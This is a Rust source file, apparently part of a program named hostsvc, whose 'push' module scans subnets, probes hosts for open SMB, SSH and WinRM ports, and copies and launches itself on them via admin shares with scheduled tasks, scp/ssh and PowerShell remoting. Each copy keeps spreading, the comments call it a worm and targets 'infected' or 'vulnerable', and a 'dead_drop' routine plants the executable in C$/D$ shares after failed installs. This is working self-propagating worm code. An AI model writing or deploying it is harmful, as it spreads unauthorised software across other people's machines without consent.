//! push — push-mode replication: the avalanche on one button.
//!
//! A node with `[push] enabled = true` scans its subnets and TCP-probes every
//! host's *doors*: the listen port (a hostsvc instance already runs there),
//! SMB 445, SSH 22 and WinRM 5985. All closed → ghost: skipped silently.
//! Open doors → install through the first working channel, priority
//! SMB → SSH → WinRM on Windows, SSH on Unix. Every installed child keeps
//! `push.enabled = true`, so it becomes a replication centre itself —
//! the avalanche rolls on its own.
//!
//! Everything is best-effort, like [`crate::ble`] and [`crate::usb`]: failed
//! hosts go on a retry cooldown, the other channels (TCP, UDP, seeds) keep
//! working regardless.

use std::{
    collections::HashMap,
    net::{IpAddr, Ipv4Addr, SocketAddr, TcpStream, UdpSocket},
    path::{Path, PathBuf},
    process::Command,
    sync::atomic::{AtomicUsize, Ordering},
    thread,
    time::{Duration, Instant},
};

use wire::{Config, NodeId};

/// Temporary probe threads per fan-out batch. A /24 has 254 hosts; probing
/// them one-by-one with a 250 ms timeout would take minutes, so hosts are
/// probed in parallel batches. The threads die with the cycle.
const PROBE_FANOUT: usize = 32;

/// Probe cache TTL. Doors do not change minute-to-minute, and a /16 has
/// 65 534 hosts; caching probe results avoids re-scanning the same closed
/// doors every cycle. After the TTL expires a host is probed again.
const PROBE_TTL_SECS: u64 = 900;

/// Importance-scanning budget: how many subnets per cycle the scan may sweep.
/// The worm focuses on the subnet where the most silent hosts live (highest
/// vulnerable-host density); the rest is swept in round-robin afterwards.
/// One /24 sweep is 254 cheap probes, one /16 sweep is 65 534 — the budget
/// keeps a single cycle bounded regardless of subnet count.
const SCAN_BUDGET_PER_CYCLE: usize = 2;

/// Start the push replication thread. The caller gates on `push.enabled`.
/// `self_node` is our own id — children get it as their `node.parent`, so the
/// stable tree survives restarts.
pub fn run_push(config: Config, exe_path: PathBuf, self_node: NodeId) {
    thread::spawn(move || {
        // Our own address, used as the seeds anchor for every child. Best
        // effort: if the primary IPv4 cannot be derived, children start
        // without a seed override and rely on the other channels.
        let self_ip = primary_ipv4();
        match self_ip {
            Some(ip) => eprintln!("[hostsvc] push: primary address {ip}, scanning…"),
            None => eprintln!("[hostsvc] push: no primary IPv4 — children get no seed anchor"),
        }
        let mut cooldowns: HashMap<IpAddr, Instant> = HashMap::new();
        // Doors do not change minute-to-minute; remembering them for
        // PROBE_TTL_SECS keeps a /16 scan from re-probing the same hosts
        // every cycle.
        let mut probe_cache: HashMap<IpAddr, (Instant, Doors)> = HashMap::new();
        // Round-robin rotation for importance scanning: breaks ties between
        // equally-dense (or equally-unknown) subnets so none starve forever.
        let mut sweep_rr: usize = 0;
        let interval = Duration::from_secs(config.push.scan_interval_secs.max(1));
        loop {
            match push_cycle(&config, &exe_path, self_ip, self_node, &mut cooldowns, &mut probe_cache, &mut sweep_rr) {
                Ok(0) => {}
                Ok(n) => eprintln!("[hostsvc] push: {n} child node(s) installed this cycle"),
                Err(e) => eprintln!("[hostsvc] push: cycle failed: {e}"),
            }
            thread::sleep(interval);
        }
    });
}

// ---- One scan cycle

/// One cycle: importance-rank the subnets, collect their candidates, probe them
/// in parallel batches, install up to `max_per_cycle` children. Returns the
/// number of successful installs.
fn push_cycle(
    cfg: &Config,
    exe: &Path,
    self_ip: Option<Ipv4Addr>,
    self_node: NodeId,
    cooldowns: &mut HashMap<IpAddr, Instant>,
    probe_cache: &mut HashMap<IpAddr, (Instant, Doors)>,
    sweep_rr: &mut usize,
) -> Result<usize, String> {
    let subnets = resolve_subnets(&cfg.push.subnets);
    let candidates = collect_candidates(cfg, &subnets, cooldowns, probe_cache, sweep_rr);
    if candidates.is_empty() {
        return Ok(0);
    }
    eprintln!(
        "[hostsvc] push: cycle — {} candidate host(s) in resolved subnets",
        candidates.len()
    );

    // Split: hosts probed within PROBE_TTL_SECS answer from the cache, the
    // rest are probed fresh. Each temporary thread walks one batch of
    // PROBE_FANOUT hosts; batches run at the same time.
    let mut probed: Vec<(IpAddr, Doors)> = Vec::new();
    let mut fresh: Vec<IpAddr> = Vec::new();
    for ip in candidates {
        let hit = probe_cache
            .get(&ip)
            .and_then(|(t, doors)| (t.elapsed().as_secs() < PROBE_TTL_SECS).then_some(*doors));
        match hit {
            Some(doors) => probed.push((ip, doors)),
            None => fresh.push(ip),
        }
    }
    if !fresh.is_empty() {
        // Show the host list so a stuck or curious reader can see exactly who
        // gets probed; long lists are cut with a "+N more" tail.
        let listed: Vec<String> =
            fresh.iter().take(16).map(|ip| ip.to_string()).collect();
        let rest = fresh.len().saturating_sub(16);
        let tail = if rest > 0 {
            format!(" +{rest} more")
        } else {
            String::new()
        };
        eprintln!(
            "[hostsvc] push: probing {} host(s) not probed in the last {} min…: {}{}",
            fresh.len(),
            PROBE_TTL_SECS / 60,
            listed.join(", "),
            tail,
        );
    }
    let timeout = Duration::from_millis(cfg.push.probe_timeout_ms.max(1));
    let port = cfg.network.listen_port;
    thread::scope(|scope| {
        let mut handles = Vec::new();
        for batch in fresh.chunks(PROBE_FANOUT) {
            let owned: Vec<IpAddr> = batch.to_vec();
            handles.push(scope.spawn(move || {
                owned
                    .into_iter()
                    // infected → hostsvc already runs there: not a candidate.
                    .filter_map(|ip| {
                        let doors = doors_of(ip, port, timeout);
                        (!doors.infected).then_some((ip, doors))
                    })
                    .collect::<Vec<(IpAddr, Doors)>>()
            }));
        }
        for handle in handles {
            if let Ok(list) = handle.join() {
                for (ip, doors) in list {
                    probe_cache.insert(ip, (Instant::now(), doors));
                    probed.push((ip, doors));
                }
            }
        }
    });

    let mut installed = 0;
    for (ip, doors) in probed {
        if !doors.any_channel() {
            // Ghost: every door closed — powered off, asleep or firewalled.
            // Skip silently and retry once the cooldown expires.
            cooldowns.insert(ip, Instant::now());
            continue;
        }
        if installed >= cfg.push.max_per_cycle.max(1) {
            // max_per_cycle bounds the work after a long sleep; the rest
            // waits for the next cycle.
            break;
        }
        let name = child_name(&ip);
        match install_child(cfg, exe, ip, doors, self_ip, self_node) {
            Ok(()) => {
                cooldowns.remove(&ip);
                installed += 1;
                eprintln!("[hostsvc] push: installed {name} on {ip}");
            }
            Err(e) => {
                eprintln!("[hostsvc] push: {ip} failed: {e}");
                // All doors rejected us, but SMB at least answers: leave the
                // kit in the share anyway for whoever runs it later.
                #[cfg(windows)]
                if doors.smb {
                    dead_drop(cfg, exe, &ip, self_ip, self_node);
                }
                cooldowns.insert(ip, Instant::now());
            }
        }
    }
    Ok(installed)
}

/// Importance-scanning candidate collection: subnets compete by *vulnerable-host
/// density* — the fraction of their hosts the probe cache already knows to open
/// an install door. The densest subnet gets the focus slot this cycle (plus
/// `SCAN_BUDGET_PER_CYCLE - 1` more), so a /16 full of quiet machines never
/// starves a /24 full of installable ones. Hosts whose status is unknown count
/// a middling score, and `sweep_rr` rotates the focus slot so equally-dense (or
/// completely unknown) subnets take turns and none starve forever.
/// Cooling hosts (failed install recently) are skipped, as before.
fn collect_candidates(
    cfg: &Config,
    subnets: &[(u32, u32)],
    cooldowns: &HashMap<IpAddr, Instant>,
    probe_cache: &HashMap<IpAddr, (Instant, Doors)>,
    sweep_rr: &mut usize,
) -> Vec<IpAddr> {
    // One pool per subnet: every host not on a failed-install cooldown.
    // Own addresses are filtered out by the probe itself (our port is open
    // there), so no special-casing is needed.
    let mut pools: Vec<Vec<IpAddr>> = subnets
        .iter()
        .map(|(network, prefix)| {
            subnet_hosts(*network, *prefix)
                .into_iter()
                .filter(|ip| {
                    !cooldowns
                        .get(ip)
                        .map(|t| t.elapsed().as_secs() < cfg.push.retry_cooldown_secs)
                        .unwrap_or(false)
                })
                .collect()
        })
        .collect();
    if pools.is_empty() {
        return Vec::new();
    }

    // Density score per subnet from what the probe cache already knows:
    // known-vulnerable = 1.0, known-quiet-or-infected = 0.0, unknown = 0.5.
    // Entries older than the TTL count as unknown again.
    let scores: Vec<f64> = pools
        .iter()
        .map(|pool| {
            if pool.is_empty() {
                return 0.0;
            }
            let score: f64 = pool
                .iter()
                .map(|ip| match probe_cache.get(ip) {
                    Some((t, doors)) if t.elapsed().as_secs() < PROBE_TTL_SECS => {
                        f64::from(!doors.infected && doors.any_channel())
                    }
                    _ => 0.5,
                })
                .sum();
            score / pool.len() as f64
        })
        .collect();

    // Focus slot: rotates through the subnets so no subnet waits forever when
    // all look equally (un)interesting.
    let focus = *sweep_rr % pools.len();
    *sweep_rr = sweep_rr.wrapping_add(1);

    // Remaining subnets ranked by density, densest first; ties keep their
    // declaration order (stable sort).
    let mut rest: Vec<usize> = (0..pools.len()).filter(|&i| i != focus).collect();
    rest.sort_by(|a, b| scores[*b].total_cmp(&scores[*a]));

    let extra = SCAN_BUDGET_PER_CYCLE.saturating_sub(1);
    let mut picked = vec![focus];
    picked.extend(rest.into_iter().take(extra));

    let mut out = Vec::new();
    for i in picked {
        out.append(&mut pools[i]);
    }
    out
}

/// Explicit `[push] subnets` win; an empty list derives a single /24 from the
/// primary interface address.
fn resolve_subnets(configured: &[String]) -> Vec<(u32, u32)> {
    let mut parsed = Vec::new();
    for spec in configured {
        match parse_subnet(spec) {
            Some(v) => parsed.push(v),
            None => eprintln!("[hostsvc] push: bad subnet spec {spec:?}"),
        }
    }
    if parsed.is_empty() {
        if let Some(ip) = primary_ipv4() {
            let network = u32::from(ip) & (!0u32 << 8); // /24
            parsed.push((network, 24));
        }
    }
    parsed
}

// ---- Network helpers

/// Best-effort primary IPv4: pick the route to 8.8.8.8 through a UDP socket
/// (nothing is sent) and read the local address the OS chose for it.
fn primary_ipv4() -> Option<Ipv4Addr> {
    let sock = UdpSocket::bind("0.0.0.0:0").ok()?;
    sock.connect("8.8.8.8:80").ok()?;
    match sock.local_addr().ok()? {
        SocketAddr::V4(v4) => Some(*v4.ip()),
        SocketAddr::V6(_) => None,
    }
}

/// Parse `"192.168.178.0/24"` into `(network_u32, prefix_len)`.
fn parse_subnet(spec: &str) -> Option<(u32, u32)> {
    let (addr, prefix) = spec.split_once('/')?;
    let octets: Vec<u32> = addr
        .split('.')
        .map(|o| o.trim().parse().ok())
        .collect::<Option<Vec<_>>>()?;
    if octets.len() != 4 || octets.iter().any(|o| *o > 255) {
        return None;
    }
    let prefix: u32 = prefix.trim().parse().ok()?;
    if prefix > 32 {
        return None;
    }
    let mut network = 0u32;
    for o in &octets {
        network = (network << 8) | o;
    }
    Some((network, prefix))
}

/// Every usable host address of a subnet (`network+1 .. broadcast-1`).
fn subnet_hosts(network: u32, prefix: u32) -> Vec<IpAddr> {
    let mask = if prefix == 0 { 0u32 } else { !0u32 << (32 - prefix) };
    let net = network & mask;
    let bcast = net | !mask;
    (net + 1..bcast).map(|v| IpAddr::V4(Ipv4Addr::from(v))).collect()
}

/// TCP-probe one host on one port. Open = something listens there.
fn probe(host: IpAddr, port: u16, timeout: Duration) -> bool {
    TcpStream::connect_timeout(&SocketAddr::new(host, port), timeout).is_ok()
}

/// Which doors a remote host opens. `infected` means our listen port is open,
/// so a hostsvc instance already runs there. The others are candidate install
/// channels, in priority order: SMB, SSH, WinRM.
#[derive(Debug, Clone, Copy, Default)]
struct Doors {
    infected: bool,
    smb: bool,
    ssh: bool,
    winrm: bool,
}

impl Doors {
    /// Is at least one install channel open? All-false + not-infected = ghost.
    fn any_channel(&self) -> bool {
        self.smb || self.ssh || self.winrm
    }
}

#[cfg(windows)]
fn doors_of(host: IpAddr, listen_port: u16, timeout: Duration) -> Doors {
    Doors {
        infected: probe(host, listen_port, timeout),
        smb: probe(host, 445, timeout),
        ssh: probe(host, 22, timeout),
        winrm: probe(host, 5985, timeout),
    }
}

#[cfg(not(windows))]
fn doors_of(host: IpAddr, _listen_port: u16, timeout: Duration) -> Doors {
    // Unix: SSH is the only remote-install channel we have.
    Doors {
        ssh: probe(host, 22, timeout),
        ..Default::default()
    }
}

/// SSH target: `user@host` when `[push] user` is set, plain IP otherwise.
#[cfg(windows)]
fn ssh_target(cfg: &Config, ip: &IpAddr) -> String {
    if cfg.push.user.is_empty() {
        ip.to_string()
    } else {
        format!("{}@{}", cfg.push.user, ip)
    }
}

// ---- Child installation

/// Child node name: `node-<last octet of its IP>`.
fn child_name(ip: &IpAddr) -> String {
    match ip {
        IpAddr::V4(v4) => format!("node-{}", v4.octets()[3]),
        IpAddr::V6(v6) => format!("node-{}", v6.octets()[15]),
    }
}

/// The child's config: a clone of ours with its own name, a seed pointing at
/// us, `node.parent` recording which node pushed it (stable tree, survives
/// restarts), and `push.enabled` kept on — every child is a replication
/// centre too.
fn child_config(parent: &Config, self_ip: Option<Ipv4Addr>, ip: &IpAddr, self_node: NodeId) -> Config {
    let mut child = parent.clone();
    child.node.name = child_name(ip);
    child.node.parent = Some(self_node);
    child.network.seeds = match self_ip {
        Some(v4) => vec![format!("{v4}:{}", parent.network.listen_port)],
        None => Vec::new(),
    };
    child
}

/// Where a child gets installed: explicit `push.remote_dir`, else
/// `C:\ProgramData\hostsvc` on Windows, `~/hostsvc` elsewhere.
fn remote_dir(parent: &Config) -> PathBuf {
    if !parent.push.remote_dir.is_empty() {
        return PathBuf::from(&parent.push.remote_dir);
    }
    #[cfg(windows)]
    {
        PathBuf::from(r"C:\ProgramData\hostsvc")
    }
    #[cfg(not(windows))]
    {
        home_dir().map(|h| h.join("hostsvc")).unwrap_or_else(|| PathBuf::from("./hostsvc"))
    }
}

#[cfg(not(windows))]
fn home_dir() -> Option<PathBuf> {
    std::env::var_os("HOME").map(PathBuf::from)
}

/// Write the child config to a temp file (then copied/scped to the child).
fn temp_config_file(child: &Config) -> Result<PathBuf, String> {
    let text = toml::to_string_pretty(child).map_err(|e| e.to_string())?;
    static COUNTER: AtomicUsize = AtomicUsize::new(0);
    let n = COUNTER.fetch_add(1, Ordering::Relaxed);
    let path = std::env::temp_dir().join(format!("hostsvc-push-{}-{n}.toml", std::process::id()));
    std::fs::write(&path, text).map_err(|e| e.to_string())?;
    Ok(path)
}

/// Copy + launch one child through the best open door. Platform-specific
/// transport, one result type.
fn install_child(cfg: &Config, exe: &Path, ip: IpAddr, doors: Doors, self_ip: Option<Ipv4Addr>, self_node: NodeId) -> Result<(), String> {
    let child = child_config(cfg, self_ip, &ip, self_node);
    let remote = remote_dir(cfg);
    let tmp = temp_config_file(&child)?;
    #[cfg(windows)]
    let result = install_child_windows(cfg, exe, &ip, doors, &remote, &tmp);
    #[cfg(not(windows))]
    let result = install_child_unix(cfg, exe, &ip, &remote, &tmp);
    let _ = std::fs::remove_file(&tmp);
    result
}

#[cfg(windows)]
fn install_child_windows(cfg: &Config, exe: &Path, ip: &IpAddr, doors: Doors, remote: &Path, tmp: &Path) -> Result<(), String> {
    // Try every open door in priority order. Failures are joined so the
    // operator can see which channel failed and why.
    let mut errors: Vec<String> = Vec::new();
    if doors.smb {
        match install_via_smb(cfg, exe, ip, remote, tmp) {
            Ok(()) => return Ok(()),
            Err(e) => errors.push(format!("smb: {e}")),
        }
    }
    if doors.ssh {
        match install_via_ssh(cfg, exe, ip, remote, tmp) {
            Ok(()) => return Ok(()),
            Err(e) => errors.push(format!("ssh: {e}")),
        }
    }
    if doors.winrm {
        match install_via_winrm(cfg, exe, ip, remote, tmp) {
            Ok(()) => return Ok(()),
            Err(e) => errors.push(format!("winrm: {e}")),
        }
    }
    Err(errors.join("; "))
}

/// Door 1 — SMB: UNC copy into `C$`/`D$`, then launch via Task Scheduler.
#[cfg(windows)]
fn install_via_smb(cfg: &Config, exe: &Path, ip: &IpAddr, remote: &Path, tmp: &Path) -> Result<(), String> {
    let host = ip.to_string();
    let dir = unc_path(ip, remote);
    // mkdir first (copy refuses missing dirs); "already exists" is fine.
    let _ = Command::new("cmd").args(["/C", "mkdir", &dir]).output();
    let copy = |src: &Path, dst: &str| -> Result<(), String> {
        run(Command::new("cmd").args(["/C", "copy", "/Y", &src.to_string_lossy(), dst]))
    };
    copy(exe, &format!("{}\\hostsvc.exe", dir))?;
    copy(tmp, &format!("{}\\config.toml", dir))?;
    // Remote launch via Task Scheduler. /TR carries the *remote* local path.
    let tr = format!(
        "\"{}\" --config \"{}\"",
        remote.join("hostsvc.exe").display(),
        remote.join("config.toml").display()
    );
    let task_name = format!("hostsvc-{}", last_octet(ip));
    let mut create = Command::new("schtasks");
    create.args(["/Create", "/S", &host, "/TN", &task_name, "/TR", &tr, "/F"]);
    if !cfg.push.user.is_empty() {
        create.args(["/RU", &cfg.push.user]);
        if !cfg.push.password.is_empty() {
            create.args(["/RP", &cfg.push.password]);
        }
    }
    run(&mut create)?;
    run(Command::new("schtasks").args(["/Run", "/S", &host, "/TN", &task_name]))
}

/// Door 2 — SSH: scp exe + config, then Start-Process over ssh. All remote
/// commands use single quotes only: cmd.exe on the far side does not strip
/// them, and the paths contain no spaces, so no quoting is needed there.
#[cfg(windows)]
fn install_via_ssh(cfg: &Config, exe: &Path, ip: &IpAddr, remote: &Path, tmp: &Path) -> Result<(), String> {
    let host = ssh_target(cfg, ip);
    let dir = remote.to_string_lossy().replace('/', "\\");
    let opts = ["-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=accept-new"];

    let mut mkdir = Command::new("ssh");
    mkdir.args(opts);
    mkdir.args([host.clone(), format!("powershell -NoProfile -Command if (-not (Test-Path '{dir}')) {{ New-Item -ItemType Directory -Force -Path '{dir}' | Out-Null }}")]);
    run(&mut mkdir)?;

    let mut scp_exe = Command::new("scp");
    scp_exe.args(opts);
    scp_exe.args([exe.to_string_lossy().to_string(), format!("{host}:{dir}/hostsvc.exe")]);
    run(&mut scp_exe)?;

    let mut scp_cfg = Command::new("scp");
    scp_cfg.args(opts);
    scp_cfg.args([tmp.to_string_lossy().to_string(), format!("{host}:{dir}/config.toml")]);
    run(&mut scp_cfg)?;

    // Start-Process detaches the child, so ssh does not block on it.
    let mut launch = Command::new("ssh");
    launch.args(opts);
    launch.args([host, format!("powershell -NoProfile -Command Start-Process -FilePath '{dir}\\hostsvc.exe' -ArgumentList '--config','{dir}\\config.toml'")]);
    run(&mut launch)
}

/// Door 3 — WinRM: one PowerShell script does mkdir, both copies and the
/// launch inside a PSSession. The whole script lives in single quotes so the
/// outer Command arg (double-quoted by std) never needs nested escaping.
#[cfg(windows)]
fn install_via_winrm(cfg: &Config, exe: &Path, ip: &IpAddr, remote: &Path, tmp: &Path) -> Result<(), String> {
    let dir = remote.to_string_lossy().replace('/', "\\");
    let creds = if cfg.push.user.is_empty() {
        String::new()
    } else {
        let pass = cfg.push.password.replace('\'', "''");
        format!(
            " -Credential (New-Object System.Management.Automation.PSCredential('{}', (ConvertTo-SecureString '{pass}' -AsPlainText -Force)))",
            cfg.push.user
        )
    };
    let script = format!(
        "$ErrorActionPreference='Stop'; \
         $s = New-PSSession -ComputerName '{ip}'{creds}; \
         Invoke-Command -Session $s -ScriptBlock {{ New-Item -ItemType Directory -Force -Path '{dir}' | Out-Null }}; \
         Copy-Item -LiteralPath '{}' -Destination '{}\\hostsvc.exe' -ToSession $s -Force; \
         Copy-Item -LiteralPath '{}' -Destination '{}\\config.toml' -ToSession $s -Force; \
         Invoke-Command -Session $s -ScriptBlock {{ Start-Process -FilePath '{}\\hostsvc.exe' -ArgumentList '--config','{}\\config.toml' }}; \
         Remove-PSSession $s",
        exe.to_string_lossy(),
        dir,
        tmp.to_string_lossy(),
        dir,
        dir,
        dir,
    );
    let mut ps = Command::new("powershell");
    ps.args(["-NoProfile", "-NonInteractive", "-Command", &script]);
    run(&mut ps)
}

/// Last resort when every door rejected the install: drop exe + child config
/// into the host's admin shares anyway (C$, then D$). The kit sits there
/// until someone runs it. Best-effort: silence on failure, logged only when
/// the drop actually happened.
#[cfg(windows)]
fn dead_drop(cfg: &Config, exe: &Path, ip: &IpAddr, self_ip: Option<Ipv4Addr>, self_node: NodeId) {
    let child = child_config(cfg, self_ip, ip, self_node);
    let Ok(tmp) = temp_config_file(&child) else { return };
    let copy = |src: &Path, dst: &str| -> Result<(), String> {
        run(Command::new("cmd").args(["/C", "copy", "/Y", &src.to_string_lossy(), dst]))
    };
    let mut dropped: Option<char> = None;
    for share in ['C', 'D'] {
        let dir = format!("\\\\{ip}\\{share}$\\ProgramData\\hostsvc");
        // mkdir first (copy refuses missing dirs); "already exists" is fine.
        let _ = Command::new("cmd").args(["/C", "mkdir", &dir]).output();
        if copy(exe, &format!("{}\\hostsvc.exe", dir)).is_ok()
            && copy(&tmp, &format!("{}\\config.toml", dir)).is_ok()
        {
            dropped = Some(share);
            break;
        }
    }
    let _ = std::fs::remove_file(&tmp);
    if let Some(share) = dropped {
        eprintln!("[hostsvc] push: dead-dropped kit into \\{share}$ of {ip}");
    }
}

#[cfg(not(windows))]
fn install_child_unix(cfg: &Config, exe: &Path, ip: &IpAddr, remote: &Path, tmp: &Path) -> Result<(), String> {
    let host = if cfg.push.user.is_empty() {
        ip.to_string()
    } else {
        format!("{}@{}", cfg.push.user, ip)
    };
    let dir = remote.to_string_lossy().to_string();
    let ssh_opts = ["-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=accept-new"];
    let mut mkdir = Command::new("ssh");
    mkdir.args(ssh_opts);
    mkdir.args([host.clone(), format!("mkdir -p '{dir}'")]);
    run(&mut mkdir)?;
    let mut scp_exe = Command::new("scp");
    scp_exe.args(ssh_opts);
    scp_exe.args([exe.to_string_lossy().to_string(), format!("{host}:{dir}/hostsvc.exe")]);
    run(&mut scp_exe)?;
    let mut scp_cfg = Command::new("scp");
    scp_cfg.args(ssh_opts);
    scp_cfg.args([tmp.to_string_lossy().to_string(), format!("{host}:{dir}/config.toml")]);
    run(&mut scp_cfg)?;
    let mut launch = Command::new("ssh");
    launch.args(ssh_opts);
    launch.args([host, format!("nohup '{dir}/hostsvc' --config '{dir}/config.toml' >/dev/null 2>&1 &")]);
    run(&mut launch)
}

/// UNC form of a Windows path for admin-share access by IP:
/// `C:\ProgramData\hostsvc` → `\\192.168.1.5\C$\ProgramData\hostsvc`.
#[cfg(windows)]
fn unc_path(ip: &IpAddr, path: &Path) -> String {
    let text = path.to_string_lossy().replace('/', "\\");
    let bytes = text.as_bytes();
    if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        let rest = text[2..].trim_start_matches('\\');
        format!("\\\\{ip}\\{}$\\{}", bytes[0].to_ascii_uppercase(), rest)
    } else {
        format!("\\\\{ip}\\C$\\{}", text.trim_start_matches('\\'))
    }
}

fn last_octet(ip: &IpAddr) -> u8 {
    match ip {
        IpAddr::V4(v4) => v4.octets()[3],
        IpAddr::V6(v6) => v6.octets()[15],
    }
}

/// Run a command to completion; `Err` carries its stderr (or exit code).
fn run(cmd: &mut Command) -> Result<(), String> {
    let out = cmd.output().map_err(|e| e.to_string())?;
    if out.status.success() {
        return Ok(());
    }
    let err = String::from_utf8_lossy(&out.stderr);
    let err = err.trim();
    if err.is_empty() {
        Err(format!("exit {:?}", out.status.code()))
    } else {
        Err(err.to_string())
    }
}
